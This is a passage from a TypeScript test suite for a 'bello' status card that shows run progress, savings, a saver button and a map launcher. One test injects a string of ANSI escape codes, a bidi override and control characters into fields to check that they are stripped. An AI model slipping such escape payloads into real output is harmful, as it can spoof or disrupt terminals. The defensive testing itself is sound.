    expect(drawn.filter(Boolean)).toEqual(colours)
  })
}

test('the file cannot bring a command, a control character or a strange number into the card', async ($, on) => {
  const at = session(on)
  const evil = '\u001b[2J\u202eno\nw\u0007'
  await begin($)
  const band = await mountBand($)
  await command($)
  const drawn = async (run: object) => {
    at.write(run, 1)
    await at.look()
    const rows = await band.rows()
    expect(rows.join('')).not.toMatch(/[\p{Cc}\p{Cf}]/u)
    return rows
  }
  const saver = { name: 'kitchen sink', percent: 9, note: '', command: 'bello --log-distiller' }
  const steps = [{ ...WITHOUT, name: evil }, { ...THIS, amount: evil }, { ...NEXT, amount: '$0' }]
  const rows = await drawn({ ...DONE, said: evil, time: evil, saving: { ...SAVING, percent: 1e9 }, saver, steps })
  expect(rows.slice(-4)).toEqual(['[2Jnow', BUTTONS, '', 'bello  done in [2Jnow   /bello'])
  expect(rows.filter(row => /without|next|\$/.test(row))).toEqual([])
  for (const wrong of [{ steps: 'all' }, { steps: [null, 5, {}] }, { steps: [{ ...THIS, share: 7 }] }, { steps: [{ ...THIS, share: {} }] }, { steps: [WITHOUT, NEXT] }]) {
    expect((await drawn({ ...DONE, ...wrong })).join('')).not.toMatch(/\$|Turn it/)
  }
  for (const stretches of ['all', [null, 5, {}], [{ name: evil, since: -5 }, { name: 'code', since: 1e300 }, { name: 'review', since: 'x' }], Array(1000).fill({ name: 'code', since: 9 })]) {
    expect((await drawn({ ...RUNNING, seconds: 1e300, stretches })).join('')).toContain(RUNNING.said)
  }
})

test('only a saver of ours with a whole number of per cent gets a button', async ($, on) => {
  const at = session(on)
  at.write(DONE)
  await begin($)
  const band = await mountBand($)
  await command($)
  expect(await band.find({ type: 'Button', key: 'saver' })).toBeDefined()
  for (const wrong of [{ name: 'Log distiller' }, { name: 'constructor' }, { name: ['log distiller'] }, { percent: 0 }, { percent: 100 }, { percent: 9.5 }, { percent: '9' }]) {
    at.write({ ...DONE, saver: { ...DONE.saver, ...wrong } }, 1)
    await at.look()
    expect((await band.rows()).filter(row => /next run|test logs|Turn it/.test(row))).toEqual([])
  }
})

for (const [name, code, told] of [
  ['is opened for this project without a shell', 0, []],
  ['that ends with an error is told of', 1, ["The map did not start. In the project's folder: bello ui"]],
  ['that cannot start is told of', null, ["The map did not start. In the project's folder: bello ui"]],
] as [string, number | null, string[]][]) {
  test(`a map ${name}`, async ($, on) => {
    const at = session(on, { code })
    at.write(DONE)
    await begin($)
    const band = await mountBand($)
    await command($)
    await band.press({ key: 'map' })
    await at.clock.advance(100)
    expect(at.started.map(call => call.argv)).toEqual([['bello', 'ui', '/project']])
    expect(at.toasts).toEqual(told)
  })
}

test('the desktop app gets the same card with the pixels as a picture', async ($, on) => {
  const at = session(on)
  at.write(RUNNING)
  await begin($, 'desktop')
  const band = await mountBand($, { surface: 'desktop' })
  await command($)
  const { source, alt } = (await band.find({ type: 'Svg' })).props
  expect([source.slice(0, 5), alt]).toEqual(['<svg ', RUNNING.said])
  at.write(DONE)
  await at.look()
  expect((await band.rows()).filter(row => /\$|run/.test(row)).join('\n')).toMatch(/\$8\.80\n.*\$5\.90 +<svg> +about \$5\.37\n.*this run.* next run/)
  await at.clock.advance(3000)
  expect(at.blits).toEqual([])
})

test('without a run the card says so, and where there is no band /bello answers with text', async ($, on) => {
  const at = session(on)
  await begin($, null)
  expect(await command($)).toEqual({ text: 'No Bello run to show in this project.' })
  at.write(DONE)
  expect(await command($)).toEqual({ text: DONE.summary.join('\n') })
})
